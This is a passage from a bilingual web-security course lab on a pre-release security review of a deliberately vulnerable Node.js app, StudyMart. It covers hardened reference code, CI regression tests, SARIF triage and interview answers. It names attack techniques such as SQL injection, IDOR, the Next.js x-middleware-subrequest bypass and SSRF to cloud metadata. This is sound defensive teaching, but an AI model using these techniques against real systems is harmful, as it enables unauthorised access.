        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));
    long totalVnd = item.getPriceVnd() * dto.qty(); <span class="tok-comment">// ignores any client unitPrice</span>
    Order saved = orders.save(new Order(userId, item.getId(), dto.qty(), totalVnd));
    return ResponseEntity.status(HttpStatus.CREATED).body(OrderReceipt.from(saved));
  }

  @GetMapping("/{id}")
  public OrderReceipt getOne(@PathVariable String id, @AuthenticationPrincipal Jwt jwt) {
    return orders.findByIdAndOwnerId(id, jwt.getSubject())
        .map(OrderReceipt::from)
        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));
  }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — removing a leaked <code>NEXT_PUBLIC_*</code> secret from source code and thinking the job is done.</strong> Once a secret has been committed to Git or shipped in a browser JavaScript bundle, treat it as permanently compromised. Removing the line from <code>checkout.tsx</code> stops <em>future</em> leaks, but you must still <strong>rotate the credential immediately</strong> at the provider (and scrub or audit Git history if needed — see <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a> and <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>).</p></div>

<h3>7. How companies do it &amp; What interviewers will ask</h3>
<p><strong>How engineering teams run pre-release security reviews:</strong> Mature teams never treat security review as a heroic all-nighter the night before launch. Instead, they run a four-part rhythm: (1) <strong>PR-level CI gates</strong> run Semgrep diff-scans, lockfile checks, and unit/security regression tests (<code>node:test</code> / JUnit) on every pull request; (2) <strong>scheduled repository scans</strong> run CodeQL and ZAP baseline scans against staging, uploading unified SARIF 2.1.0 results to the security tab with mandatory expiry dates on every accepted waiver; (3) <strong>human peer review</strong> triggered via <code>CODEOWNERS</code> (a Git repo file that auto-assigns mandatory reviewers whenever a PR touches sensitive folders like auth or payments) focuses on trust boundaries (auth, payments, uploads, RBAC, webhooks) where scanners are blind; and (4) <strong>release sign-off</strong> requires both zero blocking SARIF findings and a passing security regression suite before deploying to production.</p>

<p><strong>Three interview questions directly from this lab (with crisp R-E-F-T cues):</strong></p>
<ol>
<li><strong>“Your CI runs CodeQL, Semgrep, and ZAP with zero errors. Is the release safe to ship?”</strong><br>
<em>Short answer:</em> No. Scanners catch syntax and configuration flaws (SQLi, XSS, missing headers, leaked env prefixes) very well, but they produce False Negatives on business logic — such as negative checkout quantities, missing <code>owner_id</code> checks (IDOR), or forgetting to verify <code>role_version</code> on password reset. You still need targeted manual dataflow review on sensitive routes plus automated regression tests.</li>
<li><strong>“A developer asks to suppress a ZAP CSP warning in SARIF because fixing inline scripts will take two sprints. How do you handle it safely?”</strong><br>
<em>Short answer:</em> Never use a permanent global ignore. Record the suppression against its specific fingerprint in a version-controlled triage baseline with four required fields: <code>disposition</code>, named <code>owner</code>, concrete justification/mitigation, and a short <code>expiresOn</code> date — enforced by CI so the build automatically fails once the deadline passes.</li>
<li><strong>“You found an IDOR and a stale-JWT bug during a pre-release review. How do you make sure neither bug ever comes back in future sprints?”</strong><br>
<em>Short answer:</em> Centralize the guard (one shared session/<code>role_version</code> middleware and scoped repository queries rather than ad-hoc checks per route), add negative security regression tests to CI (asserting <code>404</code>/<code>403</code> for cross-user access and <code>401 SESSION_REVOKED</code> after password change), and review sibling routes/refresh paths at the same time.</li>
</ol>

<h3>✅ Reference solution (read only after trying)</h3>
<p>Compare your patched implementation with the hardened reference solution in <code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code> and the 8-test CI regression gate in <code>chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>. Notice how every single fix closes the root cause at the server boundary rather than hiding symptoms.</p>

<p><strong>Reference Script 3 — Hardened StudyMart server &amp; 12-check verification (<code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>):</strong></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/03-solution-studymart-hardened.mjs (key hardened guards)</span>
<span class="tok-comment">// Run: node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</span>
function safePresignContentType(clientType, filename) {
  const ct = String(clientType || '').toLowerCase();
  const ext = path.extname(String(filename || '')).toLowerCase();
  const activeTypes = /(html|svg|javascript|ecmascript|xml)/i;
  const activeExts = new Set(['.html', '.htm', '.svg', '.js', '.mjs', '.xml']);
  if (!ct || activeTypes.test(ct) || activeExts.has(ext)) {
    return 'application/octet-stream';
  }
  return ct;
}

function keyBelongsToUser(objectKey, userId) {
  const key = String(objectKey || '');
  if (key.includes('..') || key.includes('&#92;&#92;')) return false;
  return key.startsWith(&#96;uploads/&#36;{userId}/&#96;);
}

function verifySession(token, db) {
  if (!token) return { ok: false, code: 'UNAUTHORIZED' };
  const parts = token.split('.');
  if (parts.length !== 3) return { ok: false, code: 'UNAUTHORIZED' };
  let header;
  try { header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8')); }
  catch { return { ok: false, code: 'UNAUTHORIZED' }; }
  if (header.alg !== 'HS256') return { ok: false, code: 'INVALID_ALG' };
  const expected = crypto.createHmac('sha256', JWT_SECRET)
    .update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
  const a = Buffer.from(parts[2]), b = Buffer.from(expected);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return { ok: false, code: 'UNAUTHORIZED' };
  }
  const claims = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  const user = db.prepare('SELECT id, email, role, role_version FROM users WHERE id = ?').get(claims.sub);
  if (!user || claims.rv !== user.role_version) {
    return { ok: false, code: 'SESSION_REVOKED' };
  }
  return { ok: true, user };
}</code></pre>

<p>Real output when running <code>node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>:</p>
<div class="out">=== LAB 10 SOLUTION VERIFICATION: StudyMart (HARDENED) ===
[PASS] CHK-01 (10.1-Static) -&gt; next.config.mjs hardened
[PASS] CHK-02 (10.1-Static) -&gt; Dockerfile pinned &amp; non-root (USER node)
[PASS] CHK-03 (10.1-Static) -&gt; No secret in NEXT_PUBLIC_*
[PASS] HTTP-01 (10.1-HTTP) -&gt; nosniff + X-Frame-Options: DENY + strict CSP present
[PASS] HTTP-02 (10.1-HTTP) -&gt; Evil origin rejected by CORS allow-list
[PASS] SCAN-01 (10.2-DAST) -&gt; SQLi UNION blocked cleanly (rows=0)
[PASS] SCAN-02 (10.2-DAST) -&gt; XSS payload HTML-escaped
[PASS] REV-01 (10.3-Manual) -&gt; Negative qty=400; forged price ignored (totalVnd=240000)
[PASS] REV-02 (10.3-Manual) -&gt; IDOR blocked with status=404
[PASS] REV-03 (10.3-Manual) -&gt; Mass assignment ignored (role remains student)
[PASS] REV-04 (10.3-Manual) -&gt; Old JWT -&gt; 401 SESSION_REVOKED; fresh JWT -&gt; 200
[PASS] REV-05 (10.3-Manual) -&gt; SVG downgraded to application/octet-stream; unowned key -&gt; 403 KEY_NOT_OWNED
Hardened Score: 12/12 PASS -&gt; Release Gate: APPROVED</div>

<p><strong>Reference Script 4 — Automated 8-test CI regression gate (<code>chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>):</strong></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/04-solution-ci-gate.test.mjs (run with node --test --test-reporter=spec)</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { startHardenedServer, createDb, signToken } from './03-solution-studymart-hardened.mjs';
import { evaluateSarifGate, sarifReport, triageBaseline, EVAL_DATE } from './02-sarif-triage-starter.mjs';

const TEST_PORT = 18583;
let db, server;

test.before(async () =&gt; {
  db = createDb();
  server = await startHardenedServer(db, TEST_PORT);
});

test.after(async () =&gt; {
  await new Promise((resolve) =&gt; server.close(resolve));
  db.close();
});

<span class="tok-comment">// 8 regression tests (LAB10-01 .. LAB10-08):</span>
<span class="tok-comment">// LAB10-01..07 test hardened StudyMart server (headers/CORS, SQLi, XSS, pricing, IDOR/mass assignment, role_version, uploads)</span>
<span class="tok-comment">// LAB10-08 imports the real evaluateSarifGate directly from 02-sarif-triage-starter.mjs:</span>
test('LAB10-08: Real SARIF triage gate rejects active TPs + expired waivers and passes clean baseline', () =&gt; {
  const initial = evaluateSarifGate(sarifReport, triageBaseline, EVAL_DATE);
  assert.equal(initial.verdict, 'FAIL');
  assert.equal(initial.totalBlocking, 4); <span class="tok-comment">// 3 active TPs + 1 expired waiver</span>

  const resolvedFps = new Set([
    'fp-sqli-materials-search', 'fp-next-public-webhook', 'fp-zap-preview-xss', 'fp-zap-missing-csp'
  ]);
  const cleanedSarif = {
    ...sarifReport,
    runs: sarifReport.runs.map((run) =&gt; ({
      ...run,
      results: run.results.filter((r) =&gt; !resolvedFps.has(r.fingerprints.primary))
    }))
  };
  const afterFix = evaluateSarifGate(cleanedSarif, triageBaseline, EVAL_DATE);
  assert.equal(afterFix.verdict, 'PASS');
  assert.equal(afterFix.totalBlocking, 0);
});</code></pre>

<p>Real output when running <code>node --test --test-reporter=spec chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>:</p>
<div class="out">✔ LAB10-01: Security headers set and untrusted CORS origin rejected (18.158125ms)
✔ LAB10-02: Parameterized SQL search blocks UNION credential dump (3.186833ms)
✔ LAB10-03: Preview route escapes Reflected XSS script tags (2.206708ms)
✔ LAB10-04: Checkout rejects negative qty and uses server DB price (6.807834ms)
✔ LAB10-05: IDOR blocked on another student order and mass assignment ignored (4.721083ms)
✔ LAB10-06: Password change revokes old JWT immediately via role_version (7.16925ms)
✔ LAB10-07: Upload presign downgrades SVG and complete rejects unowned key (4.915708ms)
✔ LAB10-08: Real SARIF triage gate rejects active TPs + expired waivers and passes clean baseline (0.281208ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 130.642875</div>

<h3>🚀 Stretch challenges</h3>
<p>Finished early with <code>12/12 PASS</code> and <code>8/8</code> tests green? Level up with these three real-world extensions:</p>
<ul>
<li><strong>Stretch 1 — Add a concurrent wallet-balance TOCTOU test (Time-of-Check to Time-of-Use — a race window between checking a condition and updating state):</strong> Add a <code>balance_vnd</code> column to StudyMart’s <code>users</code> table, send two simultaneous <code>POST /api/orders</code> calls via <code>Promise.all</code> when the student only has enough balance for one order, and lock the fix with an atomic SQL conditional update (<code>WHERE id = ? AND balance_vnd &gt;= ?</code>) plus test <code>LAB10-09</code>.</li>
<li><strong>Stretch 2 (Extension — consult the Semgrep rule-syntax docs) — Write a custom Semgrep YAML rule:</strong> Author a local Semgrep rule that flags any route calling a presign helper without first passing <code>contentType</code> through <code>safePresignContentType</code>, so future teammate PRs get caught automatically in CI (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>). Minimal starter hint in YAML: combine <code>pattern: presignUpload($KEY, $CT)</code> with <code>pattern-not: presignUpload($KEY, safePresignContentType(...))</code> inside a <code>patterns:</code> block.</li>
<li><strong>Stretch 3 — Add an orphan-upload cleanup job with ownership check:</strong> Simulate a scheduled cron job that deletes expired pending uploads from <code>uploads</code>, and write a test proving that even if an attacker somehow inserted a foreign key into the pending queue, the cleanup job refuses to delete any object whose prefix does not match the queue creator.</li>
</ul>

<h3>🛠 Course Project Milestone 10: Full Security Review of Your Project</h3>
<p>Now apply the exact Chapter 10 pipeline to the <strong>course-long project topic</strong> you registered in Section 0 (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here</a>). The table below shows what Milestone 10 means for each suggested topic; if you registered a self-chosen topic, apply the same five deliverables and document any domain-specific adjustments in your README.</p>

<table>
<thead>
<tr><th>Course project topic</th><th>What you audit, fix, and lock in Milestone 10</th></tr>
</thead>
<tbody>
<tr><td><strong>LabFlow (Lab room booking API)</strong></td><td>Run 6-layer checklist + ZAP/Semgrep/CodeQL SARIF triage; manually audit booking cancellation/approval routes for IDOR and double-booking races; verify JWT revocation after password change; lock with <code>node:test</code> CI gate.</td></tr>
<tr><td><strong>Mini online course store</strong></td><td>Audit checkout pricing/coupon totals (server-authoritative DB price), course-video presigned URLs (<code>safePresignContentType</code> + ownership), enrollment access control (unpaid student cannot fetch lessons), and zero <code>NEXT_PUBLIC_*</code> payment secrets.</td></tr>
<tr><td><strong>Points wallet &amp; sandbox payment</strong></td><td>Audit transfer/redeem routes for negative amounts, mass assignment on wallet balance, webhook HMAC verification (<code>timingSafeEqual</code>), and concurrent double-spend protection; triage SARIF findings with expiring waivers.</td></tr>
<tr><td><strong>Mini social network</strong></td><td>Audit bio/post Markdown sanitization + strict CSP, DM/profile block privacy (re-check block status at event time, not stale cache), avatar/media presign type downgrading, and moderator role boundaries.</td></tr>
<tr><td><strong>Assignment / capstone submission portal</strong></td><td>Audit student file uploads (block active HTML/SVG/JS, prevent deleting or overwriting another student’s submission key), grade-edit RBAC (student cannot call lecturer endpoints), and deadline tamper checks strictly using server clock.</td></tr>
<tr><td><strong>Self-chosen topic</strong></td><td>Pick your 3 highest-risk user flows (auth/session, money or privileged state mutation, file/external integration), run executable checklist + SARIF triage + manual dataflow audit, fix every root cause, and add automated regression tests.</td></tr>
</tbody>
</table>

<div class="callout ok">
<p><strong>🎯 Done when (Milestone 10 acceptance criteria):</strong></p>
<ul>
<li><code>docs/security-review-ch10.md</code> exists in your project repo with: (a) your executable checklist commands &amp; pass/fail log, (b) SARIF triage summary (TP / valid FP with owner + expiry / manual FN), (c) at least 3 findings written in <strong>R-E-F-T</strong> format and 1 <strong>STAR-S</strong> story.</li>
<li><code>security/triage-baseline.json</code> has zero expired waivers and every accepted FP has an owner, reason, and expiry date.</li>
<li><code>tests/security-gate.test.mjs</code> (or equivalent JUnit/MockMvc test in Spring Boot) runs green in CI covering your top security fixes (negative cases returning <code>400</code>/<code>401</code>/<code>403</code>/<code>404</code>).</li>
</ul>
</div>

<p><strong>📤 Submit Milestone 10:</strong> Push a clean commit or tag (for example <code>milestone-10-security-review</code>) to your course project repository containing <code>docs/security-review-ch10.md</code>, <code>security/triage-baseline.json</code>, your fixes, and your green CI test output, then verify every item in “Done when” above. Once Milestone 10 is solid, you are ready to tackle the full 10-vulnerability capstone application in <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Lesson 11.1</a>!</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> and observe <code>0/12 PASS -&gt; Release Gate: BLOCKED</code>.</li>
<li>Run <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>, then edit a copy of the script to simulate fixing all 4 blocking scanner alerts: delete the 3 active True Positive results and the expired <code>fp-zap-missing-csp</code> result from the <code>results</code> arrays inside <code>sarifReport</code> (or update its waiver only with a justified future <code>expiresOn</code>), then re-run and expect <code>SARIF Gate Verdict: PASS (0 scanner blocking + 5 manual logic bugs)</code>.</li>
<li>Copy <code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> to a scratch file and fix at least 4 failures yourself before inspecting <code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>.</li>
<li>Run <code>node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code> and <code>node --test --test-reporter=spec chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code> to verify all fixes and CI regression tests locally.</li>
</ol>
<p><strong>Done when:</strong> You have reproduced <code>0/12 PASS</code> on the starter, reproduced <code>SARIF Gate Verdict: FAIL</code> due to 3 active True Positives + 1 expired waiver (4 blocking), verified <code>12/12 PASS</code> on the hardened StudyMart build, and seen <code>pass 8 / fail 0</code> from <code>04-solution-ci-gate.test.mjs</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Pre-release Security Gate</span><span class="v">An automated + peer-reviewed checklist and test bar that blocks deployment whenever critical findings or expired waivers remain.</span></div>
<div class="kv"><span class="k">SARIF 2.1.0</span><span class="v">Standard JSON interchange format (OASIS) used to aggregate findings from SAST/DAST tools such as CodeQL, Semgrep, and ZAP.</span></div>
<div class="kv"><span class="k">Expiring Waiver (Triage Baseline)</span><span class="v">A documented, owner-signed temporary exception for a False Positive or accepted risk that automatically re-opens as blocking once <code>expiresOn</code> passes.</span></div>
<div class="kv"><span class="k">False Negative (FN)</span><span class="v">A real vulnerability that automated scanners fail to report — especially business-logic and client-trust flaws that require manual dataflow review.</span></div>
<div class="kv"><span class="k">Server as Source of Truth</span><span class="v">Design rule stating prices, roles, ownership, session validity, and upload destinations must always come from the server and DB, never raw client input.</span></div>
<div class="kv"><span class="k">Session Revocation (<code>role_version</code>)</span><span class="v">Server-side version counter incremented on password change or role change and checked against JWT claims so stolen tokens die immediately.</span></div>
<div class="kv"><span class="k">R-E-F-T &amp; STAR-S</span><span class="v">Structured security communication frameworks: Root cause &rarr; Exploit &rarr; Fix &rarr; Test/Trade-off, and Situation &rarr; Threat &rarr; Action &rarr; Result &rarr; Safeguard.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Real pre-release security reviews combine four layers in sequence: executable config/HTTP checklists (10.1), multi-tool SARIF 2.1.0 triage (10.2), manual client-trust dataflow audits (10.3), and R-E-F-T / STAR-S defense (10.4).</li>
<li>Every SARIF suppression must carry a specific fingerprint, owner, rationale, and expiry date — CI must fail automatically when any waiver expires.</li>
<li>Clean scanner output never guarantees a secure release: StudyMart’s five business-logic flaws (price/qty, IDOR, mass assignment, stale JWT, unsafe presign/key hijack) produced zero scanner alerts.</li>
<li>Every fix must live at the server boundary and be shared across sibling routes (such as <code>verifySession</code> and <code>safePresignContentType</code>), then locked in <code>node:test</code> so regressions cannot sneak back in.</li>
<li>Removing a leaked <code>NEXT_PUBLIC_*</code> secret from source code is only half the fix — always rotate the exposed credential immediately.</li>
<li>Completing Milestone 10 on your own course project gives you real evidence, reproducible test logs, and STAR-S stories for OJT and capstone interviews before entering the Chapter 11 capstone.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">Lesson 10.1 — A security checklist for Node + Next.js apps</span><span class="lc-sub">Review the 6-layer executable checklist commands used in Stage 1 of this lab.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">Lesson 10.2 — Scanners: ZAP, Semgrep, CodeQL</span><span class="lc-sub">Revisit SARIF 2.1.0 triage, False Positives, and CI scanner configuration.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Lesson 10.3 — Reviewing a real codebase</span><span class="lc-sub">Revisit forward/backward dataflow tracing and the six classic client-trust bugs.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">
  <span class="lc-ico">🎤</span>
  <span class="lc-body"><span class="lc-title">Lesson 10.4 — Security interview questions</span><span class="lc-sub">Brush up on the R-E-F-T and STAR-S frameworks and OWASP Top 10:2025 interview hooks.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🏥</span>
  <span class="lc-body"><span class="lc-title">Next up: Lesson 11.1 — Capstone: Finding the ten vulnerabilities</span><span class="lc-sub">Take your Chapter 10 review workflow into the full 10-bug ClinicBook capstone audit.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 (Official)</span><span class="lc-sub">Official reference for mapping every Lab 10 and Milestone 10 finding to A01:2025–A10:2025.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Authoritative Node.js hardening checklist for headers, validation, auth, and safe coding.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Node.js Built-in Test Runner (node:test)</span><span class="lc-sub">Official documentation for writing zero-dependency CI security regression suites.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Related course: DevSecOps — Security in CI/CD</span><span class="lc-sub">Go deeper on automating SARIF gates, secret scanning, and release hardening in GitHub Actions.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 10 · Bài 10.5 · Lab &amp; Mốc dự án 10</span>
<h2>Tự chạy trọn buổi rà soát bảo mật trước phát hành, vá tận gốc và bảo vệ như trưởng nhóm</h2>
<p class="lead">Học tách rời từng bài về checklist (bảng kiểm), công cụ quét, rà soát mã nguồn và câu hỏi phỏng vấn mới chỉ là một nửa kỹ năng. Ngoài đi làm thật, cả bốn mảnh ghép đó diễn ra liền mạch trong đúng một buổi chiều ngay trước giờ bấm nút phát hành. Trong bài lab này, bạn tiếp quản một ứng dụng Node.js + SQLite cố ý cài lỗ (<strong>StudyMart</strong>) chạy cục bộ trên <code>127.0.0.1</code>, chạy bộ kiểm 12 mục thực thi được, lọc báo cáo SARIF 2.1.0 gộp ba công cụ (bắt quả tang 1 miễn trừ quá hạn và 5 điểm mù của máy quét), tự tay lần luồng dữ liệu vá sạch lỗi tin client, khoá bản vá bằng bộ test CI 8 ca với <code>node:test</code>, luyện trả lời theo khung <strong>R-E-F-T</strong> &amp; <strong>STAR-S</strong>, rồi áp đúng quy trình đó vào dự án xuyên khoá của chính bạn cho <strong>Mốc dự án 10</strong>.</p>

<h3>1. Bối cảnh như đi làm thật: Buổi kiểm tra trước giờ bay của StudyMart</h3>
<p>Hãy hình dung bài lab Chương 10 giống như <strong>buổi bay sát hạch kiểm tra toàn bộ buồng lái (pre-flight checkride)</strong> trước khi phi công được chở khách một mình. Ở các bài <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> đến <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>, bạn đã luyện từng đồng hồ một: chạy checklist có lệnh kiểm, vận hành máy quét (ZAP, Semgrep, CodeQL) và đọc báo cáo SARIF, truy vết luồng dữ liệu không tin cậy trong kho mã thật, và giải thích nguyên nhân gốc khi phỏng vấn. Hôm nay, giám khảo đặt bạn vào ghế lái để thực hiện trọn vẹn cả chuỗi từ đầu tới cuối.</p>
<p><strong>Đề bài giao cho bạn:</strong> Một nhóm sinh viên 3 người sắp đẩy bản <strong>StudyMart</strong> — backend mini bán tài liệu học tập và vé workshop (Node.js + SQLite + giao diện Next.js + Docker) — lên máy chủ ngay trước buổi chấm mốc đồ án SWP391 hoặc buổi review sprint khi đi thực tập OJT (On-the-Job Training). Bạn là người trực rà soát bảo mật (security reviewer). Nhóm đã chạy máy quét tự động ra một tệp <strong>SARIF 2.1.0</strong> (Static Analysis Results Interchange Format — chuẩn JSON gộp cảnh báo từ nhiều công cụ quét vào cùng một báo cáo; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>), nhưng chưa ai kiểm cấu hình repo, chưa ai soát xem miễn trừ tạm thời (waiver) đã quá hạn chưa, và cũng chưa ai tự đọc luồng nghiệp vụ. <strong>Nếu bạn chỉ liếc qua báo cáo máy quét rồi bấm “Deploy” thì sao?</strong> Bạn sẽ đẩy thẳng bí mật webhook ra trình duyệt qua biến <code>NEXT_PUBLIC_*</code>, để lọt một miễn trừ thiếu CSP đã quá hạn từ nhiều tháng trước, cho phép đặt đơn số lượng âm, để sinh viên này đọc trộm hoá đơn và chiếm khoá tệp tải lên của sinh viên khác, và để JWT bị lộ vẫn sống khoẻ ngay cả sau khi nạn nhân đổi mật khẩu.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Chặng 1 · 10.1</span><span class="lz-t">Checklist thực thi được</span><span class="lz-d">Quét cấu hình kho mã (<code>next.config.mjs</code>, <code>Dockerfile</code>, <code>NEXT_PUBLIC_*</code>) và đo header HTTP + CORS trực tiếp trên <code>127.0.0.1</code>.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 2 · 10.2</span><span class="lz-t">Lọc báo cáo SARIF 2.1.0</span><span class="lz-d">Tách dương tính thật (True Positive) khỏi dương tính giả có chứng cứ (False Positive), bắt miễn trừ quá hạn và ghi nhận âm tính giả (False Negative) máy quét bỏ sót.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 3 · 10.3</span><span class="lz-t">Rà soát mã nguồn bằng mắt</span><span class="lz-d">Đi theo luồng <code>Nguồn &rarr; Ranh giới tin cậy &rarr; Chốt chặn &rarr; Đích</code> để bắt sửa giá/số lượng âm, IDOR, mass assignment, JWT cũ và tải tệp không an toàn.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 4 · 10.1–10.3</span><span class="lz-t">Vá tận gốc &amp; Cổng CI</span><span class="lz-d">Vá mọi lỗi tại server (nguồn chân lý duy nhất), chạy lại bộ kiểm 12 mục tới <code>12/12 PASS</code> và khoá chặt bằng <code>node:test</code>.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 5 · 10.4</span><span class="lz-t">Bảo vệ R-E-F-T &amp; Mốc 10</span><span class="lz-d">Trình bày gọn gàng theo khung R-E-F-T / STAR-S cho reviewer hoặc phỏng vấn viên, rồi áp trọn quy trình lên dự án xuyên khoá của bạn.</span></div>
</div>

<p><strong>Góc kẻ xấu — vì sao bỏ sót chỉ một chặng thôi cũng gây sự cố thật:</strong> Mỗi chặng trong bài lab này tương ứng với một kiểu đứt gãy đã xảy ra trong các sự cố công khai có nguồn rõ ràng:</p>
<ul>
<li><strong>Bỏ sót kiểm tra cấu hình và bản vá thực thi được — Equifax (2017, <code>CVE-2017-5638</code>, Apache Struts):</strong> Bản vá <code>CVE-2017-5638</code> có từ tháng 3/2017 nhưng hệ thống cổng khiếu nại chưa được vá và đợt quét không phát hiện ra, dẫn tới lộ khối lượng lớn dữ liệu khách hàng (<a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1</a>).</li>
<li><strong>Cấu hình biên sai kết hợp quyền quá rộng — Capital One (2019, SSRF tới metadata AWS <code>169.254.169.254</code>):</strong> Tường lửa ứng dụng cấu hình sai mở đường cho SSRF đọc thông tin xác thực tạm thời và kho lưu trữ đám mây (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>).</li>
<li><strong>SQL injection trong phần mềm thương mại — MOVEit Transfer (2023, <code>CVE-2023-34362</code>, Progress Software):</strong> Một lỗ hổng SQL injection nghiêm trọng (<strong>A05:2025 Injection</strong>, trước là A03:2021) ảnh hưởng hàng loạt tổ chức, nhắc nhở vì sao không bao giờ được bỏ qua <strong>SAST/DAST</strong> (quét tĩnh mã nguồn / quét động ứng dụng đang chạy; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) và truy vấn tham số hoá.</li>
<li><strong>Đặt niềm tin vào đúng một lớp gác cửa — Next.js Middleware Authorization Bypass (tháng 3/2025, <code>CVE-2025-29927</code> / <code>GHSA-f82v-jwr5-mffw</code>):</strong> Chỉ kiểm quyền ở <code>middleware.ts</code> mà bỏ chốt chặn bên trong từng handler khiến hệ thống vỡ phòng thủ khi header <code>x-middleware-subrequest</code> bỏ qua lớp middleware ở các bản dính lỗi (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</li>
</ul>

<div class="note-ct"><strong>Vì sao các lỗi của StudyMart trông rất quen (từ phát hiện thật trên dự án sinh viên):</strong> Ba lỗi rà soát bằng mắt khó chịu nhất trong StudyMart được dựng lại từ chính những phát hiện có thật trong sổ lỗi của một dự án sinh viên đang vận hành (không nêu tên miền, giữ đúng mức độ ghi nhận): (1) đổi mật khẩu đã tăng <code>roleVersion</code> trong cơ sở dữ liệu nhưng các tuyến REST và <code>/auth/refresh</code> không hề đối chiếu số phiên bản đó trong JWT (khiến token lộ còn gia hạn được tới 30 ngày cho tới khi thêm hàm kiểm phiên tập trung <code>401 SESSION_REVOKED</code> và test CSDL); (2) hai tuyến <strong>presigned URL</strong> (URL có chữ ký tạm thời do backend cấp để client tải tệp thẳng lên kho lưu trữ S3/R2; <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>) ký nguyên kiểu <strong>MIME</strong> (nhãn kiểu nội dung HTTP <code>Content-Type</code> như <code>image/svg+xml</code> hay <code>application/pdf</code>) client khai báo (HTML/SVG/JS) và tuyến hoàn tất tải lên chấp nhận khoá tệp của người khác không kiểm chủ (tái hiện trên MinIO lab, chưa thấy khai thác thật; sửa bằng hàm hạ kiểu an toàn dùng chung và kiểm <code>keyBelongsToUser</code>); và (3) nhúng khoá API bên thứ ba vào biến <code>NEXT_PUBLIC_*</code> thay vì đi qua proxy backend (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>). Mọi lỗi kiểu này đều lọt qua bước thử “bấm nút chạy ngon” — nhưng đều bị chặn bởi quy trình tổng hợp Chương 10.</div>

<h3>2. Yêu cầu bắt buộc của Lab 10 (5 nhiệm vụ đánh số)</h3>
<p>Hoàn thành lần lượt cả năm nhiệm vụ dưới đây dựa trên các tệp trong <code>chay/sec-10-5-lab/</code>. Đừng kéo xuống xem lời giải tham khảo ngay — hãy tự chạy và tự sửa trước để hình thành phản xạ chẩn đoán thật.</p>
<ol>
